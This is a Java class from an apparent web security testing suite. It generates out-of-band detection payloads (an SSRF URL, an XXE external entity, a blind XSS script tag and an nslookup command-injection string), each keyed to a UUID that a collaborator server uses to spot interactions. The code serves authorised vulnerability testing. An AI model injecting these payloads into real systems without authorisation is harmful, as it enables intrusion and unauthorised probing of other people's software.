package com.ironsuite.core.collaborator;

import java.util.UUID;
import java.util.concurrent.ConcurrentHashMap;

/**
 * Generates OOB detection payloads that embed unique UUIDs for correlation
 * with the {@link CollaboratorServer}.
 * <p>
 * Each generated payload registers its UUID so that when an interaction arrives
 * at the collaborator server, it can be correlated back to the specific payload
 * that triggered it.
 * </p>
 */
public final class CollaboratorPayloadGenerator {

    private final CollaboratorServer collaboratorServer;
    private final ConcurrentHashMap<String, String> payloadRegistry = new ConcurrentHashMap<>();

    /**
     * Create a new payload generator linked to a collaborator server.
     *
     * @param collaboratorServer the running collaborator server instance
     */
    public CollaboratorPayloadGenerator(CollaboratorServer collaboratorServer) {
        if (collaboratorServer == null) {
            throw new IllegalArgumentException("CollaboratorServer must not be null");
        }
        this.collaboratorServer = collaboratorServer;
    }

    // ── Payload generation ─────────────────────────────────────────────

    /**
     * Generate an SSRF detection payload URL.
     * <p>
     * Example output: {@code http://a1b2c3d4e5f6.collab.ironsuite.local:8080/ssrf}
     * </p>
     *
     * @return SSRF payload URL string
     */
    public String generateSsrfPayload() {
        String uuid = generateUuid();
        registerPayload(uuid, "SSRF");
        collaboratorServer.registerPayloadId(uuid);
        String subdomain = uuid + "." + collaboratorServer.getDomain();
        return "http://" + subdomain + ":" + collaboratorServer.getPort() + "/ssrf";
    }

    /**
     * Generate an XXE detection payload.
     * <p>
     * Example output:
     * <pre>{@code
     * <!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://uuid.domain:port/xxe">]><foo>&xxe;</foo>
     * }</pre>
     * </p>
     *
     * @return XXE payload XML string
     */
    public String generateXxePayload() {
        String uuid = generateUuid();
        registerPayload(uuid, "XXE");
        collaboratorServer.registerPayloadId(uuid);
        String subdomain = uuid + "." + collaboratorServer.getDomain();
        String url = "http://" + subdomain + ":" + collaboratorServer.getPort() + "/xxe";
        return "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"" + url + "\">]><foo>&xxe;</foo>";
    }

    /**
     * Generate a blind XSS detection payload.
     * <p>
     * Example output: {@code <script src="http://uuid.domain:port/xss/uuid"></script>}
     * </p>
     *
     * @return blind XSS payload script tag string
     */
    public String generateBlindXssPayload() {
        String uuid = generateUuid();
        registerPayload(uuid, "BLIND_XSS");
        collaboratorServer.registerPayloadId(uuid);
        String subdomain = uuid + "." + collaboratorServer.getDomain();
        String url = "http://" + subdomain + ":" + collaboratorServer.getPort() + "/xss/" + uuid;
        return "<script src=\"" + url + "\"></script>";
    }

    /**
     * Generate a blind command injection detection payload.
     * <p>
     * Example output: {@code nslookup uuid.collab.ironsuite.local}
     * </p>
     *
     * @return blind command injection payload (nslookup command)
     */
    public String generateBlindCmdPayload() {
        String uuid = generateUuid();
        registerPayload(uuid, "BLIND_CMD");
        collaboratorServer.registerPayloadId(uuid);
        String subdomain = uuid + "." + collaboratorServer.getDomain();
        return "nslookup " + subdomain;
    }

    // ── Registry ───────────────────────────────────────────────────────

    /**
     * Register a payload UUID with its type for later correlation.
     *
     * @param uuid the unique identifier embedded in the payload
     * @param type the payload type (SSRF, XXE, BLIND_XSS, BLIND_CMD)
     */
    public void registerPayload(String uuid, String type) {
        payloadRegistry.put(uuid, type);
    }

    /**
     * Get the type of a previously registered payload.
     *
     * @param uuid the payload UUID
     * @return the payload type, or null if not registered
     */
    public String getPayloadType(String uuid) {
        return payloadRegistry.get(uuid);
    }

    /**
     * Get the number of registered payloads.
     */
    public int getRegisteredPayloadCount() {
        return payloadRegistry.size();
    }

    /**
     * Clear all registered payloads.
     */
    public void clearRegistry() {
        payloadRegistry.clear();
    }

    // ── Helpers ─────────────────────────────────────────────────────────

    /**
     * Generate a lowercase UUID without dashes for subdomain safety.
     */
    private String generateUuid() {
        return UUID.randomUUID().toString().replace("-", "").toLowerCase();
    }
}
